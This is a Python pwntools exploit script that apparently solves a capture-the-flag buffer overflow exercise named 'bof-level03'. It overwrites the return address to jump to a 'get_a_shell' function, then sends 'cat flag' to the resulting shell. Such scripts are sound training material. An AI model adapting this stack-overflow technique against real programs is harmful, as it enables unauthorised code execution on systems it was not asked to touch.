#!/usr/bin/env python

import sys, re
from pwn import *


if len(sys.argv) == 2:
    prog = sys.argv[1]
else:
    prog=os.path.basename(os.getcwd())

context.terminal = ["tmux", "splitw", "-h"]

e = ELF('./bof-level03')

p = process(prog)

# exploit the program!

# Sending the shell address first (which just sits in the buffer),
# then 24 'A's as padding, then "?@ABCDEF" (0x464544434241403f), followed by "bcdefghi" (0x6968676665646362)
# then the RBP/Return Address overwrite with padding, and finally the shell address again for the overwrite.

addr_get_a_shell = p64(e.symbols['get_a_shell'])

buf = p.recvline()

p.sendline(addr_get_a_shell + 24 * b"A" + b"?@ABCDEF" + b"bcdefghi" + b"BBBBCCCC"+ addr_get_a_shell)

# get the flag
# p.interactive()
sleep(0.5)
p.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', p.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
